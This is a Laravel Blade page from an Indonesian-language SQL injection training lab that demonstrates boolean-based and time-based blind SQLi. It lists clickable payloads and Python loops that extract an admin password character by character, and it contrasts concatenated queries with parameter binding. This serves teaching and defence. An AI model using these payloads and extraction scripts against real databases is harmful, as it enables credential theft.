@extends('layouts.app')
@section('title', 'Blind SQL Injection')
@section('content')
<div class="container-fluid px-0">

    <div class="d-flex align-items-center justify-content-between mb-4">
        <div>
            <div class="d-flex align-items-center gap-2 mb-1">
                <span class="badge bg-danger px-2 py-1">⚠ BLIND SQLi</span>
                <h4 class="fw-bold mb-0">Blind SQL Injection Demo</h4>
            </div>
            <p class="text-muted small mb-0">Teknik SQLi ketika aplikasi tidak menampilkan data atau error secara langsung.</p>
        </div>
        <a href="{{ route('sqli-lab.index') }}" class="btn btn-outline-secondary btn-sm px-3">
            <i class="bi bi-arrow-left me-1"></i> Menu
        </a>
    </div>

    <div class="row g-3 mb-4">
        <div class="col-md-6">
            <div class="p-3 rounded-3 bg-primary bg-opacity-5 border border-primary border-opacity-25">
                <div class="fw-semibold small mb-1"><i class="bi bi-toggle-on me-1 text-primary"></i>Boolean-based Blind SQLi</div>
                <p class="text-muted small mb-2">Aplikasi memberikan respons berbeda untuk kondisi TRUE vs FALSE. Attacker mengajukan pertanyaan yes/no untuk mengekstrak data karakter per karakter.</p>
                <code class="small d-block bg-light p-2 rounded" style="font-size:0.7rem">admin' AND SUBSTRING(password,1,1)='s'-- </code>
            </div>
        </div>
        <div class="col-md-6">
            <div class="p-3 rounded-3 bg-warning bg-opacity-5 border border-warning border-opacity-25">
                <div class="fw-semibold small mb-1"><i class="bi bi-clock me-1 text-warning"></i>Time-based Blind SQLi</div>
                <p class="text-muted small mb-2">Tidak ada perbedaan output, tapi attacker menggunakan fungsi delay (SLEEP/pg_sleep) untuk mengekstrak data berdasarkan waktu respons.</p>
                <code class="small d-block bg-light p-2 rounded" style="font-size:0.7rem">1 AND (SELECT CASE WHEN (username='admin') THEN pg_sleep(3) ELSE pg_sleep(0) END FROM users) IS NULL</code>
            </div>
        </div>
    </div>

    <div class="row g-4">
        {{-- Boolean-based --}}
        <div class="col-lg-6">
            <div class="card border-0 shadow-sm h-100">
                <div class="card-body p-4">
                    <h6 class="fw-bold mb-3"><i class="bi bi-toggle-on me-2 text-primary"></i>Boolean-based Blind SQLi</h6>
                    <p class="text-muted small mb-3">Form ini mengecek apakah username ada di database. Hanya mengembalikan <strong>YES</strong> atau <strong>NO</strong>.</p>

                    <div id="booleanResult" class="mb-3" style="display:none">
                        <div class="alert mb-2 py-2 small" id="booleanAlert">
                            <strong id="booleanMessage"></strong>
                            <div class="text-muted" id="booleanTime"></div>
                        </div>
                    </div>

                    <form id="booleanForm" class="mb-3">
                        @csrf
                        <div class="input-group">
                            <input type="text" name="username" id="booleanUsername" class="form-control bg-light border-0" placeholder="Masukkan username">
                            <button type="submit" class="btn btn-primary px-3" id="booleanSubmit">
                                <i class="bi bi-search"></i>
                            </button>
                        </div>
                    </form>

                    <div id="booleanQueryBox" class="mb-3" style="display:none">
                        <pre class="bg-dark text-light p-2 rounded-3 mb-0 small" style="font-size:0.7rem"><code id="booleanQuery"></code></pre>
                    </div>

                    <div class="d-flex flex-column gap-2">
                        <div class="small fw-semibold text-muted">Coba Payload:</div>
                        @php $boolPayloads = [
                            ['label'=>'Cek user admin ada','payload'=>'admin'],
                            ['label'=>'Boolean injection - selalu TRUE','payload'=>"' OR '1'='1"],
                            ['label'=>"Cek huruf ke-1 password = 's'",'payload'=>"admin' AND SUBSTRING(password,1,1)='s'-- "],
                            ['label'=>"Cek huruf ke-2 password = 'u'",'payload'=>"admin' AND SUBSTRING(password,2,1)='u'-- "],
                            ['label'=>'Cek panjang password > 10','payload'=>"admin' AND LENGTH(password)>10-- "],
                        ]; @endphp
                        @foreach($boolPayloads as $p)
                        <button class="btn btn-outline-danger btn-sm text-start boolean-payload" data-payload="{{ $p['payload'] }}">
                            <div class="small text-muted">{{ $p['label'] }}</div>
                            <code style="font-size:0.7rem">{{ Str::limit($p['payload'], 50) }}</code>
                        </button>
                        @endforeach
                    </div>

                    <div class="alert alert-info border-0 small mt-3 mb-0">
                        <i class="bi bi-lightbulb me-1"></i>Dengan iterasi payload untuk setiap posisi dan karakter, attacker bisa extract password: <code>supersecret123</code>
                    </div>
                </div>
            </div>
        </div>

        {{-- Time-based --}}
        <div class="col-lg-6">
            <div class="card border-0 shadow-sm h-100">
                <div class="card-body p-4">
                    <h6 class="fw-bold mb-3"><i class="bi bi-clock me-2 text-warning"></i>Time-based Blind SQLi</h6>
                    <p class="text-muted small mb-3">Form ini mengambil nama produk berdasarkan ID. Tidak ada perbedaan output, tapi attacker bisa menggunakan <strong>delay</strong>.</p>

                    <div id="timeResult" class="mb-3" style="display:none">
                        <div class="alert alert-secondary mb-2 py-2 small">
                            <strong>Product: </strong><span id="timeProductName"></span>
                            <div id="timeExecution"></div>
                        </div>
                    </div>

                    <form id="timeForm" class="mb-3">
                        @csrf
                        <div class="input-group">
                            <input type="text" name="id" id="timeId" class="form-control bg-light border-0" placeholder="ID produk (1-8)">
                            <button type="submit" class="btn btn-warning px-3" id="timeSubmit">
                                <i class="bi bi-search"></i>
                            </button>
                        </div>
                    </form>

                    <div id="timeQueryBox" class="mb-3" style="display:none">
                        <pre class="bg-dark text-light p-2 rounded-3 mb-0 small" style="font-size:0.7rem"><code id="timeQuery"></code></pre>
                    </div>

                    <div class="d-flex flex-column gap-2">
                        <div class="small fw-semibold text-muted">Coba Payload (PostgreSQL):</div>
                        @php $timePayloads = [
                            ['label'=>'Normal request (baseline)','payload'=>'1'],
                            ['label'=>'Simple delay 2 detik','payload'=>'1 AND pg_sleep(2) IS NULL'],
                            ['label'=>"Delay jika password[1]='s'",'payload'=>"1 AND (SELECT CASE WHEN SUBSTRING(password,1,1)='s' THEN pg_sleep(2) ELSE pg_sleep(0) END FROM sqli_lab_users WHERE username='admin') IS NULL"],
                            ['label'=>"Delay jika password[2]='u'",'payload'=>"1 AND (SELECT CASE WHEN SUBSTRING(password,2,1)='u' THEN pg_sleep(2) ELSE pg_sleep(0) END FROM sqli_lab_users WHERE username='admin') IS NULL"],
                        ]; @endphp
                        @foreach($timePayloads as $p)
                        <button class="btn btn-outline-warning btn-sm text-start time-payload" data-payload="{{ $p['payload'] }}">
                            <div class="small text-muted">{{ $p['label'] }}</div>
                            <code style="font-size:0.7rem">{{ Str::limit($p['payload'], 50) }}</code>
                        </button>
                        @endforeach
                    </div>

                    <div class="alert alert-info border-0 small mt-3 mb-0">
                        <i class="bi bi-lightbulb me-1"></i>
                        Response <strong>&lt;500ms</strong> = FALSE. Response <strong>&gt;2000ms</strong> = TRUE (delay terjadi!)
                    </div>
                </div>
            </div>
        </div>
    </div>

    {{-- Algoritma --}}
    <div class="card border-0 shadow-sm mt-4 mb-4">
        <div class="card-body p-4">
            <h6 class="fw-bold mb-3"><i class="bi bi-code-slash me-2 text-primary"></i>Bagaimana Attacker Extract Data?</h6>
            <div class="row g-3">
                <div class="col-md-6">
                    <div class="small fw-semibold text-muted mb-2">Boolean-based (Python):</div>
                    <pre class="bg-dark text-light p-3 rounded-3 mb-0 small" style="font-size:0.72rem"><code>password = ""
charset = "abcdefghijklmnopqrstuvwxyz0123456789"

for pos in range(1, 20):
    for char in charset:
        payload = f"admin' AND SUBSTRING(password,{pos},1)='{char}'-- "
        r = requests.post(url, data={"username": payload})
        if "User EXISTS" in r.text:
            password += char
            break

# Output: supersecret123</code></pre>
                </div>
                <div class="col-md-6">
                    <div class="small fw-semibold text-muted mb-2">Time-based (Python):</div>
                    <pre class="bg-dark text-light p-3 rounded-3 mb-0 small" style="font-size:0.72rem"><code>password = ""
for pos in range(1, 20):
    for char in charset:
        payload = f"""1 AND (SELECT CASE
            WHEN SUBSTRING(password,{pos},1)='{char}'
            THEN pg_sleep(2) ELSE pg_sleep(0) END
            FROM sqli_lab_users WHERE username='admin') IS NULL"""
        start = time.time()
        requests.post(url, data={"id": payload})
        if time.time() - start > 1.5:
            password += char
            break</code></pre>
                </div>
            </div>
        </div>
    </div>

    {{-- Vulnerable vs Secure --}}
    <div class="row g-3 mb-4">
        <div class="col-md-6">
            <div class="card border-0 shadow-sm">
                <div class="card-body p-0">
                    <div class="px-4 py-3 bg-dark rounded-top"><span class="text-muted small font-monospace">❌ Kode Vulnerable</span></div>
                    <pre class="bg-dark text-light p-4 rounded-bottom mb-0 small" style="font-size:0.72rem"><code><span class="text-danger">// ID langsung di-concatenate</span>
$query = "SELECT name FROM products
          WHERE id = <span class="text-danger">{$id}</span>";

<span class="text-danger">// Username langsung masuk</span>
$query = "SELECT COUNT(*) FROM users
          WHERE username = '<span class="text-danger">{$username}</span>'";</code></pre>
                </div>
            </div>
        </div>
        <div class="col-md-6">
            <div class="card border-0 shadow-sm">
                <div class="card-body p-0">
                    <div class="px-4 py-3 bg-dark rounded-top"><span class="text-muted small font-monospace">✓ Kode Secure</span></div>
                    <pre class="bg-dark text-light p-4 rounded-bottom mb-0 small" style="font-size:0.72rem"><code><span class="text-success">// Parameter binding</span>
$product = Product::find($id);
// atau
$product = DB::select(
    "SELECT name FROM products WHERE id = <span class="text-success">?</span>",
    [<span class="text-success">$id</span>]
);

<span class="text-success">// Eloquent</span>
$exists = User::where('username', $username)->exists();</code></pre>
                </div>
            </div>
        </div>
    </div>

    <div class="d-flex justify-content-between">
        <a href="{{ route('sqli-lab.vulnerable-login') }}" class="btn btn-outline-danger btn-sm px-4"><i class="bi bi-arrow-left me-1"></i> Vulnerable Login</a>
        <a href="{{ route('sqli-lab.secure-search') }}" class="btn btn-success btn-sm px-4"><i class="bi bi-shield-check me-1"></i> Lihat Cara Aman</a>
    </div>
</div>

@push('scripts')
<script>
document.addEventListener('DOMContentLoaded', function() {
    const booleanForm = document.getElementById('booleanForm');
    booleanForm.addEventListener('submit', function(e) {
        e.preventDefault();
        const username = document.getElementById('booleanUsername').value;
        const btn = document.getElementById('booleanSubmit');
        btn.disabled = true;
        btn.innerHTML = '<span class="spinner-border spinner-border-sm"></span>';
        fetch('{{ route("sqli-lab.blind-sqli-boolean") }}', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json', 'X-CSRF-TOKEN': '{{ csrf_token() }}', 'Accept': 'application/json' },
            body: JSON.stringify({ username })
        }).then(r => r.json()).then(data => {
            const resultDiv = document.getElementById('booleanResult');
            const alert = document.getElementById('booleanAlert');
            const msg = document.getElementById('booleanMessage');
            const time = document.getElementById('booleanTime');
            resultDiv.style.display = 'block';
            document.getElementById('booleanQueryBox').style.display = 'block';
            if (data.error) {
                alert.className = 'alert alert-danger mb-2 py-2 small';
                msg.textContent = 'Error: ' + data.error;
            } else if (data.exists) {
                alert.className = 'alert alert-success mb-2 py-2 small';
                msg.textContent = 'User EXISTS! ✓';
            } else {
                alert.className = 'alert alert-secondary mb-2 py-2 small';
                msg.textContent = 'User NOT FOUND ✗';
            }
            time.textContent = 'Execution time: ' + data.executionTime + 'ms';
            document.getElementById('booleanQuery').textContent = data.query;
        }).finally(() => { btn.disabled = false; btn.innerHTML = '<i class="bi bi-search"></i>'; });
    });

    const timeForm = document.getElementById('timeForm');
    timeForm.addEventListener('submit', function(e) {
        e.preventDefault();
        const id = document.getElementById('timeId').value;
        const startTime = Date.now();
        const btn = document.getElementById('timeSubmit');
        btn.disabled = true;
        btn.innerHTML = '<span class="spinner-border spinner-border-sm"></span>';
        fetch('{{ route("sqli-lab.blind-sqli-time") }}', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json', 'X-CSRF-TOKEN': '{{ csrf_token() }}', 'Accept': 'application/json' },
            body: JSON.stringify({ id })
        }).then(r => r.json()).then(data => {
            const clientTime = Date.now() - startTime;
            document.getElementById('timeResult').style.display = 'block';
            document.getElementById('timeQueryBox').style.display = 'block';
            document.getElementById('timeProductName').textContent = data.productName || '(not found)';
            const exec = document.getElementById('timeExecution');
            exec.innerHTML = clientTime > 1500
                ? `<span class="text-danger fw-bold">⚠️ Response time: ${clientTime}ms (DELAYED!)</span>`
                : `Response time: ${clientTime}ms (normal)`;
            document.getElementById('timeQuery').textContent = data.query;
        }).finally(() => { btn.disabled = false; btn.innerHTML = '<i class="bi bi-search"></i>'; });
    });

    document.querySelectorAll('.boolean-payload').forEach(btn => {
        btn.addEventListener('click', function() { document.getElementById('booleanUsername').value = this.dataset.payload; });
    });
    document.querySelectorAll('.time-payload').forEach(btn => {
        btn.addEventListener('click', function() { document.getElementById('timeId').value = this.dataset.payload; });
    });
});
</script>
@endpush
@endsection
